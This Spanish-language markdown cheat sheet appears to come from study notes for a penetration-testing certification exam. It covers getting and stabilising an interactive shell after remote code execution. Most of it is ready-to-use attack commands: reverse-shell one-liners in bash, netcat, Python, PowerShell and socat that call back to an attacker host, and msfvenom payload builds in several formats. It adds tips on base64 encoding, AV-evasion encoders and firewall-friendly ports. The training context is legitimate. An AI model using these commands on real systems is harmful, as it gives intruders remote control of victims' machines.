# Comandos — Shells y TTY

> Conseguir una shell estable e interactiva tras lograr RCE.
> ⚠️ **Examen:** `multi/handler` y `msfvenom` permitidos contra todas; el **payload Meterpreter**, solo en la máquina donde "gastes" Metasploit. Para lo demás, shells de netcat/socat.
> Variables: `$LHOST` (tu Kali), `$LPORT` (p. ej. 443).

## 🧭 Ruta rápida

1. **Levanta el listener ANTES** de disparar el payload: `rlwrap nc -lvnp $LPORT`. (sección 1)
2. Dispara el **reverse shell** según el SO (Linux bash `/dev/tcp`; Windows PowerShell/nc.exe). (sección 2)
3. Nada más entrar, **estabiliza a TTY** (Linux: pty + `stty raw -echo`; Windows: evil-winrm/ConPty). (sección 4)
4. Captura `local.txt`/`proof.txt` con la **IP visible** ([../Informe/Capturas-obligatorias.md](../Informe/Capturas-obligatorias.md)).
- **Consejo:** usa puertos de salida comunes (80/443) para el reverse shell; muchos firewalls los dejan salir.

---

## 1. Listener

```bash
rlwrap nc -lvnp $LPORT           # rlwrap = flechas e historial (recomendado)
nc -lvnp $LPORT
# varios a la vez: tmux (Ctrl+b " para dividir)
```

**Opciones de netcat:**

| Opción | Origen | Qué hace |
|--------|--------|----------|
| `-l` | *listen* | modo escucha |
| `-v` | *verbose* | muestra detalle de la conexión |
| `-n` | *numeric* | no resuelve DNS (más rápido) |
| `-p` | *port* | puerto |
| `-lvnp` | (combinado) | escucha + verbose + sin DNS + puerto |
| `rlwrap` | — | añade historial y flechas a la shell recibida |

## 2. Reverse shells en la víctima

### Linux
```bash
bash -i >& /dev/tcp/$LHOST/$LPORT 0>&1
bash -c 'bash -i >& /dev/tcp/'$LHOST'/'$LPORT' 0>&1'
sh -i >& /dev/tcp/$LHOST/$LPORT 0>&1
nc $LHOST $LPORT -e /bin/bash
mkfifo /tmp/f; nc $LHOST $LPORT < /tmp/f | /bin/sh > /tmp/f 2>&1; rm /tmp/f
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("'$LHOST'",'$LPORT'));[os.dup2(s.fileno(),f) for f in(0,1,2)];import pty;pty.spawn("/bin/bash")'
# si hay caracteres problemáticos, codifica en base64:
echo -n 'bash -i >& /dev/tcp/LHOST/LPORT 0>&1' | base64     # víctima: echo <b64>|base64 -d|bash
```
Referencia rápida: <https://www.revshells.com> (genera payloads; no es IA).

### Windows
```powershell
# PowerShell one-liner
powershell -nop -c "$c=New-Object Net.Sockets.TCPClient('$LHOST',$LPORT);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1|Out-String);$sb2=$sb+'PS '+(pwd).Path+'> ';$sr=([text.encoding]::ASCII).GetBytes($sb2);$s.Write($sr,0,$sr.Length);$s.Flush()}"
# nc.exe
nc.exe $LHOST $LPORT -e cmd.exe
# ConPtyShell (shell interactiva real) o evil-winrm si tienes credenciales
```

## 3. msfvenom (payloads) — handler permitido en todas

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f exe  -o rev.exe
msfvenom -p linux/x64/shell_reverse_tcp   LHOST=$LHOST LPORT=$LPORT -f elf  -o rev.elf
msfvenom -p php/reverse_php               LHOST=$LHOST LPORT=$LPORT -f raw  -o rev.php
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f aspx -o rev.aspx
msfvenom -p java/jsp_shell_reverse_tcp    LHOST=$LHOST LPORT=$LPORT -f raw  -o rev.jsp
msfvenom -p java/jsp_shell_reverse_tcp    LHOST=$LHOST LPORT=$LPORT -f war  -o rev.war
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f msi  -o rev.msi
# Handler (no gasta el "comodín" Meterpreter si el payload es shell_reverse_tcp, no meterpreter)
msfconsole -q -x "use multi/handler; set payload windows/x64/shell_reverse_tcp; set LHOST $LHOST; set LPORT $LPORT; run"
```

**Opciones de msfvenom:**

| Opción | Origen | Qué hace |
|--------|--------|----------|
| `-p` | *payload* | el payload a generar |
| `LHOST` / `LPORT` | *local host/port* | IP y puerto de tu Kali (el listener) |
| `-f` | *format* | formato de salida (`exe`, `elf`, `raw`, `aspx`, `war`, `msi`) |
| `-o` | *output* | fichero de salida |
| `-e` | *encoder* | codificador (evasión de AV) |

## 4. Estabilizar a TTY

### Linux (método estándar)
```bash
# 1) pty
python3 -c 'import pty; pty.spawn("/bin/bash")'     # o: script -qc /bin/bash /dev/null
# 2) background
Ctrl+Z
# 3) en Kali
stty raw -echo; fg
# 4) ENTER, y en la shell:
export TERM=xterm
export SHELL=/bin/bash
stty rows 50 columns 200        # usa 'stty -a' en Kali para tus valores reales
```
Alternativa full-TTY con socat:
```bash
# Kali:    socat file:`tty`,raw,echo=0 TCP-LISTEN:$LPORT
# Víctima: socat TCP:$LHOST:$LPORT EXEC:'bash -li',pty,stderr,setsid,sigint,sane
```

### Windows
- Usa **evil-winrm** (si tienes credenciales) o **ConPtyShell** para una shell manejable.
- Para subir herramientas: [07-Transferencia-archivos.md](07-Transferencia-archivos.md).

## Qué llevarte

- [ ] Shell **interactiva** (no web) y estable.
- [ ] `local.txt`/`proof.txt` leídos con `cat`/`type` + IP visible.
- [ ] Listener en puerto de salida común si el reverse costaba salir.
